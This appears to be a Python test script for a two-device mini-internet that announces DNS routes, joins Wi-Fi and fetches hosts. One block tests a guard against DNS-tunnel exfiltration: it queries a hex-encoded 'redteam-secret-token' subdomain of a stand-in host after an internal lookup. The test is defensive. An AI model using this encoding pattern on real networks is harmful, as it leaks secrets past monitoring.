#!/usr/bin/env python3
"""Receipt 029: a mini-internet on two $15 sticks. Each PoP runs its own Wi-Fi, DNS (.pop zone), firewall and web origin.
Routes are announced over ESP-NOW. PoP 0 joins PoP 1's Wi-Fi as a client and browses real sites over real IP."""
import json, time
from _pop import ctl, cmd

ctl("/reset")
ids = [p["popId"].lower() for p in ctl("/pops")]
out = {"pops": ids}
out["host"] = [cmd(1, "N docs.pop"), cmd(0, "N shop.pop")]
time.sleep(2.6)
out["routesPoP0"] = cmd(0, "T"); out["routesPoP1"] = cmd(1, "T")
out["join"] = cmd(0, f"J pop-{ids[1]}", timeout=14)
def g(host): r = cmd(0, f"G {host} /"); print(host, r); return r
out["fetch"] = {h: g(h) for h in ["docs.pop", f"{ids[1]}.pop", "hello.pop", "ads.doubleclick.net", "github.com"]}
# the same sequence kernel guards the real network: internal lookup then tunnel name from the same client
out["exfil"] = {"tunnelBefore": g("x" + "7265647465616d2d7365637265742d746f6b656e.x7.example.com")}
g("vault.corp.internal")
out["exfil"]["tunnelAfterInternal"] = g("7265647465616d2d7365637265742d746f6b656e.x7.example.com")
# route withdrawal: PoP 1 stops hosting docs.pop -> NXDOMAIN; re-announce -> back
cmd(1, "W docs.pop"); out["afterWithdraw"] = g("docs.pop")
cmd(1, "N docs.pop"); out["afterReannounce"] = g("docs.pop")
out["stats"] = [{k: p.get(k) for k in ("popId", "apDns", "web", "routes", "staUp", "staIp", "freeHeap")} for p in ctl("/pops")]
print(json.dumps(out, indent=1))
